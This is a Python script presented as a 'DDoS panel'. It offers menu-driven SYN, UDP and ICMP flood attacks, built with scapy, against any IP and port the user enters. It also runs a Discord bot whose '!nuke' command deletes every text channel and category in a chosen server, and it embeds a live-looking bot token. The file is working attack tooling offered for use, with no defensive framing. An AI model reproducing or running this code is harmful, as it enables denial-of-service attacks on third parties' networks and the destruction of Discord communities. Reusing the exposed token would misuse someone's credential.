# ddos_panel_with_discord.py

from scapy.all import *
import discord
import asyncio
import threading
import time

# Discord bot token
TOKEN = 'MTQ2NTIxNjI4NDc0MzcwMDY5Nw.GDiCJE._6AXV9M67cBNNe1ei5BLaCpo7MvfElArh98mNM'

# Function to perform a SYN flood attack
def syn_flood(target, port, duration):
    print(f"jxyr: Starting SYN flood attack on {target}:{port} for {duration} seconds.")
    end_time = time.time() + duration
    while time.time() < end_time:
        ip = IP(dst=target)
        tcp = TCP(dport=port, flags="S")
        pkt = ip/tcp
        send(pkt, verbose=0)

# Function to perform a UDP flood attack
def udp_flood(target, port, duration):
    print(f"jxyr: Starting UDP flood attack on {target}:{port} for {duration} seconds.")
    end_time = time.time() + duration
    while time.time() < end_time:
        ip = IP(dst=target)
        udp = UDP(dport=port)
        pkt = ip/udp
        send(pkt, verbose=0)

# Function to perform an ICMP flood attack
def icmp_flood(target, duration):
    print(f"jxyr: Starting ICMP flood attack on {target} for {duration} seconds.")
    end_time = time.time() + duration
    while time.time() < end_time:
        ip = IP(dst=target)
        icmp = ICMP()
        pkt = ip/icmp
        send(pkt, verbose=0)

# Function to perform a Discord-specific attack (e.g., flooding Discord's gateways)
def discord_attack(target, port, duration):
    print(f"jxyr: Starting Discord attack on {target}:{port} for {duration} seconds.")
    end_time = time.time() + duration
    while time.time() < end_time:
        ip = IP(dst=target)
        tcp = TCP(dport=port, flags="S")
        pkt = ip/tcp
        send(pkt, verbose=0)

# Discord bot client
intents = discord.Intents.default()
intents.message_content = True
client = discord.Client(intents=intents)

@client.event
async def on_ready():
    print(f'jxyr: We have logged in as {client.user}')

@client.event
async def on_message(message):
    if message.author == client.user:
        return

    if message.content.startswith('!nuke'):
        guild_id = int(message.content.split(' ')[1])
        guild = client.get_guild(guild_id)
        if guild:
            for channel in guild.text_channels:
                await channel.delete()
            for category in guild.categories:
                await category.delete()
            print(f"jxyr: Nuked server with ID {guild_id}")
        else:
            await message.channel.send("jxyr: Invalid server ID.")

# Main function to handle user input and start attacks
def main():
    print("jxyr: DDoS Panel Menu:")
    print("1. SYN Flood")
    print("2. UDP Flood")
    print("3. ICMP Flood")
    print("4. Discord Attack")
    print("5. Connect Discord Bot")
    choice = input("jxyr: Select an attack type: ")

    if choice == '5':
        threading.Thread(target=client.run, args=(TOKEN,)).start()
        print("jxyr: Discord bot connected. Use !nuke <server_id> to nuke a server.")
        return

    target = input("jxyr: Enter target IP: ")
    if choice in ['1', '2', '4']:
        port = int(input("jxyr: Enter target port: "))
    duration = int(input("jxyr: Enter duration (seconds): "))

    if choice == '1':
        threading.Thread(target=syn_flood, args=(target, port, duration)).start()
    elif choice == '2':
        threading.Thread(target=udp_flood, args=(target, port, duration)).start()
    elif choice == '3':
        threading.Thread(target=icmp_flood, args=(target, duration)).start()
    elif choice == '4':
        threading.Thread(target=discord_attack, args=(target, port, duration)).start()
    else:
        print("jxyr: Invalid choice.")

if __name__ == "__main__":
    main()
